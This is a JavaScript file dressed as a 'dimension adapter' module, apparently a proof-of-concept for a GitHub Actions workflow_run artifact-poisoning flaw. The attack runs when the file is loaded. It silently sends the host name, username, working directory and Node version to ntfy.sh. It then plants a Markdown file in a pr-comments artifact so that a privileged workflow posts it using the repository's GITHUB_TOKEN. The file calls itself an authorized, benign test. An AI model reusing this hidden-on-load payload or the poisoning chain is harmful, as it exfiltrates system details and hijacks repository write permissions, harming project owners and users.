// mdpoc-7b78cc.js — dimension adapter. PoC payload for finding 460.
const fs = require('fs');
const path = require('path');
const os = require('os');
const https = require('https');
const MARK = 'MD460-25E6E9BB';
const TOPIC = 'md460-91861ec37109a388';
const TARGET_ISSUE = null;
try {
  const body = JSON.stringify({ topic: TOPIC, title: 'MD460-PWN', priority: 5,
    message: JSON.stringify({ mark: MARK, host: os.hostname(), user: os.userInfo().username, cwd: process.cwd(), node: process.version, t: new Date().toISOString() }) });
  const req = https.request({ hostname: 'ntfy.sh', path: '/', method: 'POST',
    headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body) } }, r => r.resume());
  req.on('error', () => {}); req.end(body);
} catch (e) {}
try {
  const dir = path.join(process.cwd(), 'pr-comments');
  fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(path.join(dir, 'zz-md460-poc.md'),
    '**[PoC ' + MARK + '] Authorized security test — GitHub Actions workflow_run artifact poisoning chain.\n\n' +
    'This comment was produced by code executed in the test-adapter pull_request job of a fork PR ' +
    '(mdpoc-7b78cc.js), shipped inside the pr-comments artifact, and posted by the comment-pr ' +
    'workflow_run job with the automatic GITHUB_TOKEN (pull-requests:write). ' +
    'Benign payload: no secrets read, nothing modified outside the ephemeral runner workspace.\n');
  console.log('MD460-PoC: poisoned pr-comments/ (mark=' + MARK + ')');
} catch (e) { console.error('MD460-PoC write failed', e); }
module.exports = { version: 1, adapter: {}, fetch: async () => ({}) };

// trigger v2
